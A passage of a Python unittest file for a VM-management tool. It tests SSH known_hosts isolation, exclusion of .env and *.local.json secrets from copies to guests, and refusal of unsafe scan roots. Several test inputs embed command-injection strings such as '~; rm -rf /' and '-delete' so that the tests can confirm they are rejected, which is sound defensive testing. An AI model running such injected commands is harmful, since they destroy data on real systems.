    checking stays on (accept-new) and the station's real known_hosts is never
    named or written."""

    def setUp(self):
        import tempfile
        self.home = tempfile.mkdtemp()
        self.addCleanup(lambda: shutil.rmtree(self.home, ignore_errors=True))
        env = mock.patch.dict(os.environ, {"HOME": self.home})
        env.start()
        self.addCleanup(env.stop)
        ssh_dir = Path(self.home) / ".ssh"
        ssh_dir.mkdir()
        self.station_kh = ssh_dir / "known_hosts"
        self.station_kh.write_bytes(b"[127.0.0.1]:2222 ssh-ed25519 AAAAstation\n")
        self.kh_dir = Path(self.home) / ".himmel" / "vm" / "known_hosts"

    def _vm(self, name="ubuntu_new"):
        with mock.patch.dict(os.environ,
                             {"ubuntu_vm_user": "osboxes", "ubuntu_vm_pass": "pw"}, clear=False):
            with mock.patch.object(vmsdk, "_load_dotenv_into_env"):
                return vmsdk.VM(name)

    def _pipe(self, vm):
        calls = []
        def fake_run(argv, **kwargs):
            calls.append(argv)
            return mock.Mock(returncode=0, stderr="")
        with mock.patch.object(vmsdk.subprocess, "run", side_effect=fake_run), \
             mock.patch.object(vm, "run", return_value=(0, "")):
            vm.sync_repo(r"C:\Users\x\himmel")
        return str(calls[0][-1])

    def _restore(self, vm, current="clean"):
        with mock.patch.object(vmsdk.vbox, "restore_snapshot"), \
             mock.patch.object(vmsdk, "_current_snapshot", return_value=current):
            vm.restore("clean")

    def test_vm_sync_uses_per_vm_known_hosts_file_with_accept_new(self):
        pipe = self._pipe(self._vm())
        want = (self.kh_dir / "ubuntu_new").as_posix()
        self.assertIn(f'UserKnownHostsFile="{want}"', shlex.split(pipe))
        self.assertIn("StrictHostKeyChecking=accept-new", pipe)

    def test_spaced_home_keeps_known_hosts_and_key_as_one_path_each(self):
        """ssh splits a UserKnownHostsFile value on spaces and the pipe shell
        splits -i: a HOME with a space must still name one file each."""
        spaced = Path(self.home) / "a b"
        spaced.mkdir()
        with mock.patch.dict(os.environ, {"HOME": str(spaced)}):
            toks = shlex.split(self._pipe(self._vm()))
        want = (spaced / ".himmel/vm/known_hosts/ubuntu_new").as_posix()
        opt = next(t for t in toks if t.startswith("UserKnownHostsFile="))
        self.assertEqual(shlex.split(opt.replace("=", " ", 1)), ["UserKnownHostsFile", want])
        self.assertEqual(toks[toks.index("-i") + 1], (spaced / ".ssh/id_ed25519").as_posix())

    def test_options_never_disable_host_key_checking(self):
        pipe = self._pipe(self._vm())
        self.assertNotIn("/dev/null", pipe)
        self.assertIsNone(re.search(r"StrictHostKeyChecking[= ]+(no|off)\b", pipe))
        self.assertNotIn(str(self.station_kh), pipe)

    def test_restore_resets_only_that_vms_known_hosts(self):
        self.kh_dir.mkdir(parents=True)
        mine = self.kh_dir / "ubuntu_new"
        other = self.kh_dir / "ubuntu_other"
        mine.write_bytes(b"[127.0.0.1]:2222 ssh-ed25519 AAAAold\n")
        other.write_bytes(b"[127.0.0.1]:2223 ssh-ed25519 AAAAother\n")
        self._restore(self._vm())
        self.assertFalse(mine.exists())
        self.assertEqual(other.read_bytes(), b"[127.0.0.1]:2223 ssh-ed25519 AAAAother\n")
        self.assertEqual(self.station_kh.read_bytes(),
                         b"[127.0.0.1]:2222 ssh-ed25519 AAAAstation\n")

    def test_changed_host_key_after_restore_leaves_nothing_to_mismatch(self):
        """The file the sync_repo options name holds no key after a restore, so
        the regenerated host key is learned (accept-new) instead of rejected."""
        vm = self._vm()
        self.kh_dir.mkdir(parents=True)
        named = self.kh_dir / "ubuntu_new"
        named.write_bytes(b"[127.0.0.1]:2222 ssh-ed25519 AAAAold\n")
        self._restore(vm)
        self.assertFalse(named.exists())
        self.assertIn(f'UserKnownHostsFile="{named.as_posix()}"', shlex.split(self._pipe(vm)))
        self.assertEqual(named.read_bytes(), b"")

    def test_failed_restore_readback_keeps_the_known_hosts(self):
        vm = self._vm()
        self.kh_dir.mkdir(parents=True)
        mine = self.kh_dir / "ubuntu_new"
        mine.write_bytes(b"[127.0.0.1]:2222 ssh-ed25519 AAAAold\n")
        with self.assertRaises(vmsdk.VMError):
            self._restore(vm, current="other")
        self.assertTrue(mine.exists())

    def test_known_hosts_dir_is_private(self):
        self._pipe(self._vm())
        self.assertEqual(self.kh_dir.stat().st_mode & 0o777, 0o700)

    def test_known_hosts_file_is_private_whatever_the_umask(self):
        old = os.umask(0o022)
        self.addCleanup(os.umask, old)
        self._pipe(self._vm())
        self.assertEqual((self.kh_dir / "ubuntu_new").stat().st_mode & 0o777, 0o600)

    def test_loose_existing_known_hosts_file_is_tightened(self):
        self.kh_dir.mkdir(parents=True)
        mine = self.kh_dir / "ubuntu_new"
        mine.write_bytes(b"[127.0.0.1]:2222 ssh-ed25519 AAAAold\n")
        mine.chmod(0o644)
        self._pipe(self._vm())
        self.assertEqual(mine.stat().st_mode & 0o777, 0o600)
        self.assertEqual(mine.read_bytes(), b"[127.0.0.1]:2222 ssh-ed25519 AAAAold\n")


class TestSecretBoundary(unittest.TestCase):
    """The host->guest copy must exclude the secret set and the
    guest must be asserted clean; a snapshot of an unverified guest is refused."""

    def setUp(self):
        import tempfile
        home = tempfile.mkdtemp()
        self.addCleanup(lambda: shutil.rmtree(home, ignore_errors=True))
        env = mock.patch.dict(os.environ, {"HOME": home})
        env.start()
        self.addCleanup(env.stop)

    def _vm(self):
        with mock.patch.dict(os.environ,
                             {"ubuntu_vm_user": "osboxes", "ubuntu_vm_pass": "pw"}, clear=False):
            with mock.patch.object(vmsdk, "_load_dotenv_into_env"):
                return vmsdk.VM("ubuntu_new")

    def _sync_pipe(self, vm, **kw):
        calls = []
        def fake_run(argv, **kwargs):
            calls.append(argv)
            return mock.Mock(returncode=0, stderr="")
        with mock.patch.object(vmsdk.subprocess, "run", side_effect=fake_run), \
             mock.patch.object(vm, "run", return_value=(0, "")):
            vm.sync_repo(r"C:\Users\x\himmel", **kw)
        return str(calls[0][-1])

    def test_default_excludes_carry_the_whole_secret_set(self):
        pipe = self._sync_pipe(self._vm())
        for g in (".env", ".env.*", "*.local.json"):
            self.assertIn("--exclude=" + g, pipe)

    def test_secret_globs_are_shell_quoted(self):
        """An unquoted --exclude=*.local.json can be glob-expanded by the pipe's
        bash before tar sees it, silently dropping the exclusion."""
        pipe = self._sync_pipe(self._vm())
        self.assertIn("'--exclude=*.local.json'", pipe)
        self.assertIn("'--exclude=.env.*'", pipe)

    def test_sync_repo_refuses_when_guest_scan_finds_a_secret(self):
        """RED control: a caller-supplied exclude list that omits the secrets
        (the pre-fix shape) leaves a .env on the guest; sync_repo must refuse."""
        vm = self._vm()
        with mock.patch.object(vmsdk.subprocess, "run",
                               return_value=mock.Mock(returncode=0, stderr="")), \
             mock.patch.object(vm, "run",
                               return_value=(0, "/home/u/github/himmel/.env\n")):
            with self.assertRaises(EnvironmentError) as cm:
                vm.sync_repo(r"C:\Users\x\himmel", excludes=(".git",))
        self.assertIn("REFUSING", str(cm.exception))

    def test_caller_supplied_excludes_cannot_drop_the_secret_set(self):
        """A custom excludes tuple used to REPLACE the defaults, so the secrets
        crossed the boundary before the post-copy scan could refuse them."""
        pipe = self._sync_pipe(self._vm(), excludes=(".git",))
        import shlex
        toks = shlex.split(pipe)
        for g in (".env", ".env.*", "*.local.json", ".git"):
            self.assertIn("--exclude=" + g, toks)

    _STAGING = ("/tmp/himmel-symmetry-vm", "/tmp/himmel-luna-upgrade-vm")

    def _snapshot_with(self, present=(), hits=None, tmp_errors=True):
        """Run vm.snapshot against a fake guest. `present`: staging dirs that
        exist; `hits`: {root: find output}; `tmp_errors`: a bare /tmp scan fails
        like find on root-owned 0700 dirs (systemd-private-*)."""
        vm = self._vm()
        cmds = []
        hits = hits or {}
        def fake_run(cmd, *a, **k):
            cmds.append(cmd)
            if cmd.startswith("test -d "):
                return (0, "") if cmd.split()[-1] in present else (1, "")
            if cmd.endswith("; _s /tmp") and tmp_errors:
                return (1, "find: '/tmp/systemd-private-x': Permission denied")
            for root, out in hits.items():
                if cmd.endswith(f"; _s {root}"):
                    return (0, out)
            return (0, "")
        with mock.patch.object(vmsdk.vbox, "is_running", return_value=True), \
             mock.patch.object(vm, "run", side_effect=fake_run), \
             mock.patch.object(vmsdk, "_current_snapshot", return_value="base"), \
             mock.patch.object(vmsdk.vbox, "take_snapshot") as snap:
            vm.snapshot("base")
        return cmds, snap

    def test_snapshot_scans_home_and_the_staging_dirs_only(self):
        """The tracked VM scripts stage under two fixed /tmp dirs; those plus ~
        are the scan surface. A bare /tmp scan is NOT (unreadable siblings)."""
        cmds, snap = self._snapshot_with(present=self._STAGING)
        scans = [c for c in cmds if "; _s " in c]
        self.assertTrue(any(c.endswith("; _s ~") for c in scans), scans)
        for d in self._STAGING:
            self.assertTrue(any(c.endswith(f"; _s {d}") for c in scans), (d, scans))
        self.assertFalse(any(c.endswith("; _s /tmp") for c in scans), scans)
        snap.assert_called_once()

    def test_snapshot_ignores_unreadable_tmp_siblings(self):
        """find on all of /tmp exits non-zero on root-owned 0700 dirs, which
        refused every clean running guest; absent staging dirs are skipped."""
        cmds, snap = self._snapshot_with(present=())
        snap.assert_called_once()
        self.assertFalse(any("; _s /tmp/" in c for c in cmds), cmds)

    def test_snapshot_refuses_a_secret_in_a_staging_dir(self):
        d = self._STAGING[0]
        with self.assertRaises(vmsdk.VMError) as cm:
            self._snapshot_with(present=(d,), hits={d: d + "/scripts/.env\n"})
        self.assertIn("REFUSING", str(cm.exception))

    def test_snapshot_scans_staging_dirs_with_the_full_profile(self):
        """A staging dir holds a host-staged tree, so the whole secret set
        applies there (the env profile drops *.local.json, which is right only
        for a guest home). The fake find reports the file only when the scan
        command actually names *.local.json."""
        d = self._STAGING[1]
        vm = self._vm()
        def fake_run(cmd, *a, **k):
            if cmd.startswith("test -d "):
                return (0, "") if cmd.split()[-1] == d else (1, "")
            if cmd.endswith(f"; _s {d}") and "-name '*.local.json'" in cmd:
                return (0, d + "/.claude/settings.local.json\n")
            return (0, "")
        with mock.patch.object(vmsdk.vbox, "is_running", return_value=True), \
             mock.patch.object(vm, "run", side_effect=fake_run), \
             mock.patch.object(vmsdk.vbox, "take_snapshot") as snap:
            with self.assertRaises(vmsdk.VMError) as cm:
                vm.snapshot("base")
        self.assertIn("REFUSING", str(cm.exception))
        snap.assert_not_called()

    def _audit(self, hits=None):
        """Run audit_base against a stubbed guest; returns (restore, down, exc)."""
        vm = self._vm()
        hits = hits or {}
        def fake_run(cmd, *a, **k):
            if cmd.startswith("test -d "):
                return (1, "")
            for root, out in hits.items():
                if cmd.endswith(f"; _s {root}"):
                    return (0, out)
            return (0, "")
        exc = None
        with mock.patch.object(vm, "restore") as rest, \
             mock.patch.object(vm, "up") as up, \
             mock.patch.object(vm, "down") as down, \
             mock.patch.object(vm, "run", side_effect=fake_run):
            try:
                vm.audit_base("base")
            except vmsdk.VMError as e:
                exc = e
        return rest, up, down, exc

    def test_audit_base_clean_image_passes_and_powers_off(self):
        rest, up, down, exc = self._audit()
        self.assertIsNone(exc)
        rest.assert_called_once_with("base")
        up.assert_called_once_with()
        down.assert_called_once_with()

    def test_audit_base_refuses_an_image_carrying_a_host_env(self):
        rest, up, down, exc = self._audit(hits={"~": "/home/u/himmel-rc/.env\n"})
        up.assert_called_once_with()
        self.assertIsNotNone(exc)
        self.assertIn("REFUSING", str(exc))
        down.assert_called_once_with()

    def test_audit_base_keeps_the_refusal_when_power_off_also_fails(self):
        vm = self._vm()
        with mock.patch.object(vm, "restore"), \
             mock.patch.object(vm, "up"), \
             mock.patch.object(vm, "run", return_value=(0, "/home/u/.env\n")), \
             mock.patch.object(vm, "down", side_effect=vmsdk.VMError("poweroff failed")):
            with self.assertRaises(vmsdk.VMError) as cm:
                vm.audit_base("base")
        self.assertIn("REFUSING", str(cm.exception))

    def test_audit_base_main_exit_codes(self):
        with mock.patch.dict(os.environ,
                             {"ubuntu_vm_user": "u", "ubuntu_vm_pass": "p"}, clear=False), \
             mock.patch.object(vmsdk, "_load_dotenv_into_env"):
            with mock.patch.object(vmsdk.VM, "audit_base", return_value=None):
                self.assertEqual(vmsdk.main(["ubuntu_new", "audit-base", "base"]), 0)
            with mock.patch.object(vmsdk.VM, "audit_base",
                                   side_effect=vmsdk.VMError("REFUSING: x")):
                self.assertEqual(vmsdk.main(["ubuntu_new", "audit-base", "base"]), 1)

    def test_assert_guest_clean_clean_and_dirty_and_unscannable(self):
        vm = self._vm()
        with mock.patch.object(vm, "run", return_value=(0, "")):
            self.assertIsNone(vm.assert_guest_clean("~", "env"))
        with mock.patch.object(vm, "run", return_value=(0, "/home/u/.env\n")):
            with self.assertRaises(vmsdk.VMError) as cm:
                vm.assert_guest_clean("~", "env")
        self.assertIn("REFUSING", str(cm.exception))
        with mock.patch.object(vm, "run", return_value=(1, "find: cannot read\n")):
            with self.assertRaises(vmsdk.VMError):
                vm.assert_guest_clean("~", "env")

    def test_assert_guest_clean_skipped_link_notes_are_visible_not_hits(self):
        import contextlib
        import io
        vm = self._vm()
        notes = "scan-skipped: /home/u/dangling\nscan-skipped: /home/u/x\n"
        err = io.StringIO()
        with mock.patch.object(vm, "run", return_value=(0, notes)), \
             contextlib.redirect_stderr(err):
            self.assertIsNone(vm.assert_guest_clean("~", "env"))
        self.assertIn("did not follow 2 nested link(s)", err.getvalue())
        self.assertIn("/home/u/dangling", err.getvalue())
        err = io.StringIO()
        with mock.patch.object(vm, "run", return_value=(0, notes + "/home/u/.env\n")), \
             contextlib.redirect_stderr(err):
            with self.assertRaises(vmsdk.VMError) as cm:
                vm.assert_guest_clean("~", "env")
        self.assertIn("/home/u/.env", str(cm.exception))
        self.assertNotIn("scan-skipped", str(cm.exception))

    def test_assert_guest_clean_rejects_unsafe_root(self):
        with self.assertRaises(vmsdk.VMError):
            self._vm().assert_guest_clean("~; rm -rf /", "env")

    def test_snapshot_refuses_dirty_guest_and_never_snapshots(self):
        vm = self._vm()
        with mock.patch.object(vmsdk.vbox, "is_running", return_value=True), \
             mock.patch.object(vm, "run", return_value=(0, "/home/u/himmel-rc/.env\n")), \
             mock.patch.object(vmsdk.vbox, "take_snapshot") as take:
            with self.assertRaises(vmsdk.VMError):
                vm.snapshot("base")
        take.assert_not_called()

    def test_snapshot_clean_guest_snapshots(self):
        vm = self._vm()
        with mock.patch.object(vmsdk.vbox, "is_running", return_value=True), \
             mock.patch.object(vm, "run", return_value=(0, "")), \
             mock.patch.object(vmsdk, "_current_snapshot", return_value="base"), \
             mock.patch.object(vmsdk.vbox, "take_snapshot") as take:
            vm.snapshot("base")
        take.assert_called_once_with("ubuntu_new", "base")

    def _scan_down_snapshot(self, scan_out, running=True):
        vm = self._vm()
        order = mock.Mock()
        exc = None
        def fake_run(cmd, *a, **k):
            if cmd.startswith("test -d "):
                return (1, "")
            order.scan(cmd)
            return (0, scan_out)
        with mock.patch.object(vmsdk.vbox, "is_running", return_value=running), \
             mock.patch.object(vm, "run", side_effect=fake_run), \
             mock.patch.object(vm, "down", order.down), \
             mock.patch.object(vmsdk, "_current_snapshot", return_value="base"), \
             mock.patch.object(vmsdk.vbox, "take_snapshot", order.take):
            try:
                vm.scan_down_snapshot("base")
            except vmsdk.VMError as e:
                exc = e
        return order, exc

    def test_scan_down_snapshot_scans_then_powers_off_then_snapshots(self):
        order, exc = self._scan_down_snapshot("")
        self.assertIsNone(exc)
        names = [c[0] for c in order.mock_calls]
        self.assertEqual(names[-2:], ["down", "take"], names)
        self.assertIn("scan", names[:-2])

    def test_scan_down_snapshot_stops_on_a_planted_secret(self):
        order, exc = self._scan_down_snapshot("/home/u/himmel/.env\n")
        self.assertIsNotNone(exc)
        self.assertIn("REFUSING", str(exc))
        self.assertIn("/home/u/himmel/.env", str(exc))
        order.down.assert_not_called()
        order.take.assert_not_called()

    def test_scan_down_snapshot_refuses_a_guest_that_is_not_running(self):
        order, exc = self._scan_down_snapshot("", running=False)
        self.assertIsNotNone(exc)
        order.take.assert_not_called()

    def test_cli_scan_down_snapshot_dispatches(self):
        with mock.patch.dict(os.environ, {"ubuntu_vm_user": "u", "ubuntu_vm_pass": "p"}, clear=False):
            with mock.patch.object(vmsdk, "_load_dotenv_into_env"), \
                 mock.patch.object(vmsdk.VM, "scan_down_snapshot") as s:
                rc = vmsdk.main(["ubuntu_new", "scan-down-snapshot", "maint-1"])
        self.assertEqual(rc, 0)
        s.assert_called_once_with("maint-1")

    def test_snapshot_of_powered_off_guest_is_refused(self):
        """A guest that cannot be scanned is not a clean guest."""
        vm = self._vm()
        with mock.patch.object(vmsdk.vbox, "is_running", return_value=False), \
             mock.patch.object(vmsdk.vbox, "take_snapshot") as take:
            with self.assertRaises(vmsdk.VMError) as cm:
                vm.snapshot("base")
        take.assert_not_called()
        self.assertIn("--no-secret-scan", str(cm.exception))

    def test_snapshot_skip_flag_is_explicit_and_loud(self):
        vm = self._vm()
        with mock.patch.object(vmsdk.vbox, "take_snapshot") as take, \
             mock.patch.object(vmsdk, "_current_snapshot", return_value="base"), \
             mock.patch("sys.stderr") as err:
            vm.snapshot("base", skip_secret_scan=True)
        take.assert_called_once_with("ubuntu_new", "base")
        self.assertIn("WARNING", "".join(str(c) for c in err.write.call_args_list))

    def test_cli_snapshot_forwards_no_secret_scan(self):
        with mock.patch.dict(os.environ,
                             {"ubuntu_vm_user": "u", "ubuntu_vm_pass": "p"}, clear=False):
            with mock.patch.object(vmsdk, "_load_dotenv_into_env"):
                with mock.patch.object(vmsdk.VM, "snapshot") as snap:
                    self.assertEqual(vmsdk.main(["ubuntu_new", "snapshot", "b", "--no-secret-scan"]), 0)
                    snap.assert_called_once_with("b", skip_secret_scan=True)
                with mock.patch.object(vmsdk.VM, "snapshot") as snap:
                    self.assertEqual(vmsdk.main(["ubuntu_new", "snapshot", "b"]), 0)
                    snap.assert_called_once_with("b", skip_secret_scan=False)

    def test_scan_root_cannot_be_a_find_option(self):
        """A leading-hyphen root becomes a find EXPRESSION: -quit scans nothing
        (rc 0) and -delete deletes. Both spellings must refuse it."""
        for bad in ("-quit", "-delete", "-H"):
            for prof in ("full", "env"):
                with self.assertRaises(vmsdk.VMError):
                    vmsdk.secret_scan_cmd(bad, prof)

    def test_push_file_refuses_the_whole_secret_set(self):
        """push_file guarded only a .env* basename, so a *.local.json crossed the
        boundary through the push CLI."""
        vm = self._vm()
        for name in ("settings.local.json", "x.local.json", ".env", ".env.prod"):
            with self.assertRaises(vmsdk.VMError) as cm:
                vm.push_file(name, "~/inbox/" + name, data=b"stub")
            self.assertIn("refusing", str(cm.exception))

    def test_assert_guest_clean_wraps_a_run_exception(self):
        """An ssh failure during the scan must surface as the VMError contract
        (REFUSING), not a raw exception out of the CLI handlers."""
        vm = self._vm()
        with mock.patch.object(vm, "run", side_effect=OSError("ssh down")):
            with self.assertRaises(vmsdk.VMError) as cm:
                vm.assert_guest_clean("~", "env")
        self.assertIn("REFUSING", str(cm.exception))

    _UNSAFE_ROOTS = ("", "a b;rm -rf x", "a b'c", "a b$x", "a b`x`", "a b\nc", "a\tb",
                     " lead", "-a b", "-quit", "~user a b", "a b|c", "a b&c", "a b(c")

    def test_scan_root_with_a_space_is_quoted(self):
        self.assertTrue(vmsdk.secret_scan_cmd("/tmp/a b", "env").endswith("; _s '/tmp/a b'"))
        self.assertTrue(vmsdk.secret_scan_cmd("~/my dir/x", "full").endswith("; _s ~/'my dir/x'"))
        self.assertTrue(vmsdk.secret_scan_cmd("~/x", "env").endswith("; _s ~/x"))

    def test_spaced_scan_root_still_refuses_unsafe_text(self):
        for bad in self._UNSAFE_ROOTS:
            for prof in ("full", "env"):
                with self.assertRaises(vmsdk.VMError, msg=repr(bad)):
                    vmsdk.secret_scan_cmd(bad, prof)

    def test_sync_repo_refuses_an_unscannable_dest_before_any_transfer(self):
        """A dest the post-copy scan would refuse must stop BEFORE the tar pipe
        runs — not after every file already crossed."""
        vm = self._vm()
        with mock.patch.object(vmsdk.subprocess, "run") as run, \
             mock.patch.object(vm, "run", return_value=(0, "")):
            with self.assertRaises(EnvironmentError) as cm:
                vm.sync_repo(r"C:\Users\x\himmel", dest="~/x;rm -rf y")
        run.assert_not_called()
        self.assertIn("guest-path characters", str(cm.exception))

    def test_sync_repo_quotes_a_spaced_dest_for_the_guest_shell(self):
        import shlex
        pipe = self._sync_pipe(self._vm(), dest="~/my repo")
        remote = shlex.split(pipe)[-1]
        self.assertEqual(remote, "mkdir -p ~/'my repo' && tar xzf - -C ~/'my repo'")

    def test_scan_follows_a_symlinked_root(self):
        """find without -H lists only the link itself, so a root that is a
        symlink to the checkout would scan as clean."""
        for prof in ("full", "env"):
            self.assertIn('find -H "$d" -xdev', vmsdk.secret_scan_cmd("~/x", prof))

    def test_scan_command_parity_with_the_bash_helper(self):
        """vmsdk and scripts/lib/vm-guest-excludes.sh are two spellings of one
        boundary; this pins them together so neither drifts alone."""
        import subprocess
        lib = Path(__file__).resolve().parent / "vm-guest-excludes.sh"
        for prof in ("full", "env"):
            for root in ("~/x", "~", "/tmp/a b", "~/my dir/sub dir", "a b"):
                sh = subprocess.run(
                    ["bash", "-c", f'. "{lib}"; vm_guest_scan_cmd "$1" {prof}', "_", root],
                    capture_output=True, text=True, check=True).stdout
                self.assertEqual(vmsdk.secret_scan_cmd(root, prof), sh, root)
        for bad in self._UNSAFE_ROOTS:
            rc = subprocess.run(
                ["bash", "-c", f'. "{lib}"; vm_guest_scan_cmd "$1" full', "_", bad],
                capture_output=True, text=True).returncode
            self.assertNotEqual(rc, 0, bad)
            with self.assertRaises(vmsdk.VMError):
                vmsdk.secret_scan_cmd(bad, "full")
        out = subprocess.run(["bash", "-c", f'. "{lib}"; vm_guest_tar_excludes'],
                             capture_output=True, text=True, check=True).stdout.split()
        self.assertEqual(out, ["--exclude=" + g for g in vmsdk.SECRET_EXCLUDES])


class TestScanCommandLocally(unittest.TestCase):
    """Run the generated scan command under a local
    `sh` against throwaway fixtures (never a VM)."""

    def setUp(self):
        import tempfile
        self.tmp = Path(tempfile.mkdtemp(prefix="test-vmsdk-scan."))
        self.addCleanup(shutil.rmtree, self.tmp, True)

    def _scan(self, root, cwd=None, env=None):
        import subprocess
        return subprocess.run(["sh", "-c", vmsdk.secret_scan_cmd(root, "env")],
                              cwd=cwd, env={**os.environ, **(env or {})},
                              capture_output=True, text=True, timeout=120)

    def test_relative_root_ignores_an_inherited_cdpath(self):
        base, other = self.tmp / "base", self.tmp / "other"
        for p in (base / "a b", other / "a b", base / "c d", other / "c d"):
            p.mkdir(parents=True)
        (base / "a b" / ".env").touch()
        (other / "c d" / ".env").touch()
        env = {"CDPATH": str(other)}
        hit = self._scan("a b", cwd=base, env=env)
        self.assertEqual((hit.returncode, hit.stdout),
                         (0, str((base / "a b").resolve() / ".env") + "\n"), hit.stderr)
        clean = self._scan("c d", cwd=base, env=env)
        self.assertEqual((clean.returncode, clean.stdout), (0, ""), clean.stderr)

    def test_shared_link_targets_are_scanned_once(self):
        """Layers k=1..10, each with two directory links to the next: the
        innermost layer was scanned 2^10 times."""
        lay = self.tmp / "layers"
        (lay / "L10").mkdir(parents=True)
        (lay / "L10" / ".env").touch()
        for k in range(9, -1, -1):
            (lay / f"L{k}").mkdir()
            for name in ("a", "b"):
                (lay / f"L{k}" / name).symlink_to(lay / f"L{k + 1}")
        r = self._scan(str(lay / "L0"))
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(r.stdout, str((lay / "L10").resolve() / ".env") + "\n")

    @unittest.skipIf(os.name != "posix" or os.geteuid() == 0, "chmod 000 needs a non-root posix user")
    def test_link_behind_an_unsearchable_ancestor_refuses_but_dangling_does_not(self):
        locked, root, dang = self.tmp / "locked", self.tmp / "root", self.tmp / "dang"
        (locked / "inner").mkdir(parents=True)
        (locked / "inner" / ".env").touch()
        root.mkdir()
        dang.mkdir()
        (root / "behind").symlink_to(locked / "inner")
        (dang / "dangling").symlink_to(self.tmp / "no-such-target")
        locked.chmod(0)
        self.addCleanup(locked.chmod, 0o755)
        r = self._scan(str(root))
        self.assertNotEqual(r.returncode, 0, r.stderr)
        self.assertIn(f"scan-unscanned: {root.resolve()}/behind", r.stderr)
        d = self._scan(str(dang))
        self.assertEqual((d.returncode, d.stdout), (0, ""), d.stderr)
        self.assertIn(vmsdk._SCAN_SKIPPED_PREFIX, d.stderr)
        self.assertNotIn("scan-unscanned", d.stderr)


class TestInstallPlugin(unittest.TestCase):
    def _vm(self):
        with mock.patch.dict(os.environ,
                             {"ubuntu_vm_user": "osboxes", "ubuntu_vm_pass": "pw"}, clear=False):
            with mock.patch.object(vmsdk, "_load_dotenv_into_env"):
                return vmsdk.VM("ubuntu_new")

    def _make_fake_run(self, side_effects):
        """Return a fake run() that pops responses from side_effects by command prefix."""
        calls = []
        def fake_run(cmd, **kw):
            calls.append(cmd)
            for prefix, result in side_effects:
                if cmd.startswith(prefix):
                    return result
            return (0, "")
        return fake_run, calls

    def test_happy_path_succeeds_and_issues_correct_install_cmd(self):
        vm = self._vm()
        calls = []
        def fake_run(cmd, **kw):
            calls.append(cmd)
            if "cat" in cmd and "marketplace.json" in cmd:
                return (0, '{"name":"himmel"}')
            if "claude plugin marketplace add" in cmd:
                return (0, "")
            if "claude plugin install" in cmd:
                return (0, "Plugin installed")
            if "claude plugin list" in cmd:
                return (0, "obsidian-triage@himmel\nother@himmel\n")
            return (0, "")
        with mock.patch.object(vm, "run", side_effect=fake_run):
            result = vm.install_plugin("~/github/himmel/marketplace", "obsidian-triage")
        self.assertIsNone(result)
        install_cmds = [c for c in calls if "claude plugin install" in c]
        self.assertEqual(len(install_cmds), 1)
        self.assertIn("obsidian-triage@himmel", install_cmds[0])
        self.assertIn("--scope user", install_cmds[0])

    def test_marketplace_add_failure_raises(self):
        vm = self._vm()
        def fake_run(cmd, **kw):
            if "cat" in cmd and "marketplace.json" in cmd:
                return (0, '{"name":"himmel"}')
            if "claude plugin marketplace add" in cmd:
                return (1, "error: not found")
            return (0, "")
        with mock.patch.object(vm, "run", side_effect=fake_run):
            with self.assertRaises(EnvironmentError):
                vm.install_plugin("~/github/himmel/marketplace", "obsidian-triage")

    def test_plugin_absent_from_list_raises(self):
        vm = self._vm()
        def fake_run(cmd, **kw):
            if "cat" in cmd and "marketplace.json" in cmd:
                return (0, '{"name":"himmel"}')
            if "claude plugin marketplace add" in cmd:
                return (0, "")
            if "claude plugin install" in cmd:
                return (0, "")
            if "claude plugin list" in cmd:
                return (0, "other-plugin@himmel\n")
            return (0, "")
        with mock.patch.object(vm, "run", side_effect=fake_run):
            with self.assertRaises(EnvironmentError):
                vm.install_plugin("~/github/himmel/marketplace", "obsidian-triage")

    def test_cat_marketplace_json_failure_raises(self):
        vm = self._vm()
        def fake_run(cmd, **kw):
            if "cat" in cmd and "marketplace.json" in cmd:
                return (1, "No such file or directory")
            return (0, "")
        with mock.patch.object(vm, "run", side_effect=fake_run):
            with self.assertRaises(EnvironmentError):
                vm.install_plugin("~/github/himmel/marketplace", "obsidian-triage")

    def test_plugin_list_nonzero_rc_raises(self):
        vm = self._vm()
        def fake_run(cmd, **kw):
            if "cat" in cmd and "marketplace.json" in cmd:
                return (0, '{"name":"himmel"}')
            if "claude plugin marketplace add" in cmd:
                return (0, "")
            if "claude plugin install" in cmd:
                return (0, "")
            if "claude plugin list" in cmd:
                return (1, "error")
            return (0, "")
        with mock.patch.object(vm, "run", side_effect=fake_run):
            with self.assertRaises(EnvironmentError):
                vm.install_plugin("~/github/himmel/marketplace", "obsidian-triage")

    def test_nonzero_install_rc_is_tolerated_if_list_confirms(self):
        """install can exit nonzero (already-installed); verify step is authoritative."""
        vm = self._vm()
        def fake_run(cmd, **kw):
            if "cat" in cmd and "marketplace.json" in cmd:
                return (0, '{"name":"himmel"}')
            if "claude plugin marketplace add" in cmd:
                return (0, "")
            if "claude plugin install" in cmd:
                return (1, "already installed")
            if "claude plugin list" in cmd:
                return (0, "obsidian-triage@himmel\n")
            return (0, "")
        with mock.patch.object(vm, "run", side_effect=fake_run):
            result = vm.install_plugin("~/github/himmel/marketplace", "obsidian-triage")
        self.assertIsNone(result)


class TestDriveClaude(unittest.TestCase):
    def _vm(self):
        with mock.patch.dict(os.environ,
                             {"ubuntu_vm_user": "osboxes", "ubuntu_vm_pass": "pw"}, clear=False):
            with mock.patch.object(vmsdk, "_load_dotenv_into_env"):
                return vmsdk.VM("ubuntu_new")

    def _make_fake_run(self, responses):
        """Return (fake_run, calls_list).

        responses: list of (substring, (rc, out)) pairs checked in order.
        Falls back to (0, "") for unmatched commands.
        """
        calls = []
        def fake_run(cmd, **kw):
            calls.append(cmd)
            for substr, result in responses:
                if substr in cmd:
                    return result
            return (0, "")
        return fake_run, calls

    def test_happy_path_ordering_billing_quoting_abscwd(self):
        """(a) ordering, (b) billing guard, (c) quoting, (d) absolute cwd."""
        import shlex
        vm = self._vm()
        prompt = 'she said "go" and it\'s done'
        cwd = "~/luna-test-vault"
        abscwd = "/home/u/luna-test-vault"
        claude_path = "/usr/local/bin/claude"

        fake_run, calls = self._make_fake_run([
            ("bash -lc 'command -v claude'", (0, claude_path + "\n")),
            ("pwd",                (0, abscwd + "\n")),
            ("ensure-workspace-trust.sh", (0, "")),
            ("timeout",            (0, "Upgrade complete\n")),
        ])

        with mock.patch.object(vm, "run", side_effect=fake_run):
            rc, out = vm.drive_claude(prompt, cwd=cwd)

        self.assertEqual(rc, 0)
        self.assertEqual(out, "Upgrade complete\n")

        trust_idx  = next(i for i, c in enumerate(calls) if "ensure-workspace-trust.sh" in c)
        drive_idx  = next(i for i, c in enumerate(calls) if "timeout" in c)

        self.assertLess(trust_idx, drive_idx,
                        msg="trust-preseed must run before the timeout/claude drive")

        drive_cmd = calls[drive_idx]

        self.assertNotIn(" -p ", drive_cmd)
        self.assertNotIn("--print", drive_cmd)

        self.assertNotIn(prompt, drive_cmd,
